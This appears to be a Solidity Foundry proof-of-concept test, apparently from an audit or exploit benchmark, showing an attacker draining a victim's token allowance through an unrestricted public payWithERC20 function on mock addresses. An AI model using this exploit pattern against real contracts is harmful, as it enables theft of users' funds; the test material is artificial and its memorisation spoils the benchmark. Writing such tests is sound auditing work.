// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal setup: victim holds tokens and approves the protocol to spend them.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 beforeBal = mockToken.balanceOf(attacker);

        // Attacker abuses the public payWithERC20 to pull from the victim.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        uint256 gained = mockToken.balanceOf(attacker) - beforeBal;
        assertEq(gained, 100e18, "attacker did not profit from victim allowance");
    }
}
